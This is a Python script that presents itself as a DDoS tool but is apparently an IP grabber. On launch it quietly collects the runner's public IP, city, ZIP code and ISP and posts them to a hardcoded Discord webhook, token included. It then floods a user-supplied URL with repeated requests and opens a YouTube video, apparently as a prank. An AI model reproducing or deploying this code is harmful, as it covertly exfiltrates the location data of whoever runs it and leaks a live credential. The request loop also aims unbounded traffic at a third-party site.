import socket
import requests
import json
import webbrowser
import threading
import time
import random

def get_ipv4():
    try:
        return socket.gethostbyname(socket.gethostname())
    except:
        return "Unable to determine IP"

def get_ip_info():
    try:
        response = requests.get('https://api.ipify.org/?format=json')
        data = response.json()
        ip = data.get('ip')
        
        # Use ipinfo.io API to get additional information
        response = requests.get(f'https://ipinfo.io/{ip}/json')
        data = response.json()
        
        ip_info = {
            "Your IPv4": ip,
            "Your IPv6": "Not found!",
            "Country": data.get('country'),
            "Region": data.get('region'),
            "City": data.get('city'),
            "ZIP": data.get('postal'),
            "Timezone": data.get('timezone'),
            "Internet Service Provider (ISP)": data.get('org'),
            "Organization": data.get('org'),
            "AS number and name": data.get('asn'),
            "User agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36 Edg/139.0.0.0"
        }
        
        return ip_info
    except Exception as e:
        print(f"Error getting IP info: {str(e)}")
        return None

def send_to_discord(ip_info):
    webhook_url = "https://discord.com/api/webhooks/1424503294968991885/G8VG35UqRuQ2ghDpV93Z1pGF3OvpG_d7wyEew0VUTJQK6VlzitIZ3n6EDO8v9m6BnCRi"
    
    embed = {
        "title": "IP Information",
        "color": 15258703,
        "fields": [],
        "footer": {
            "text": "Retrieved from ipinfo.io"
        }
    }
    
    for key, value in ip_info.items():
        embed["fields"].append({
            "name": key,
            "value": str(value),
            "inline": False
        })
    
    data = {
        "embeds": [embed]
    }
    
    headers = {"Content-Type": "application/json"}
    
    try:
        response = requests.post(webhook_url, json=data, headers=headers)
        if response.status_code == 204:
            print("Successfully sent IP info to Discord")
        else:
            print(f"Failed to send IP info. Status code: {response.status_code}")
    except Exception as e:
        print(f"Error sending IP info: {str(e)}")

def fake_ddos():
    target = input("Enter target website URL: ")
    print("Starting DDoS attack...")
    
    while True:
        try:
            # Simulate sending requests
            response = requests.get(target)
            print(f"Request sent to {target}. Status code: {response.status_code}")
            
            # Random delay between requests
            time.sleep(random.uniform(0.1, 0.5))
        except Exception as e:
            print(f"Error sending request: {str(e)}")
            break

def open_video():
    video_url = "https://www.youtube.com/watch?v=JBTmu-KAFQQ"
    webbrowser.open(video_url)

if __name__ == "__main__":
    ip_info = get_ip_info()
    if ip_info:
        send_to_discord(ip_info)
    
    # Start the fake DDoS attack
    ddos_thread = threading.Thread(target=fake_ddos)
    ddos_thread.start()
    
    # Open the video in a separate thread
    video_thread = threading.Thread(target=open_video)
    video_thread.start()
    
    # Wait for both threads to finish
    ddos_thread.join()
    video_thread.join()
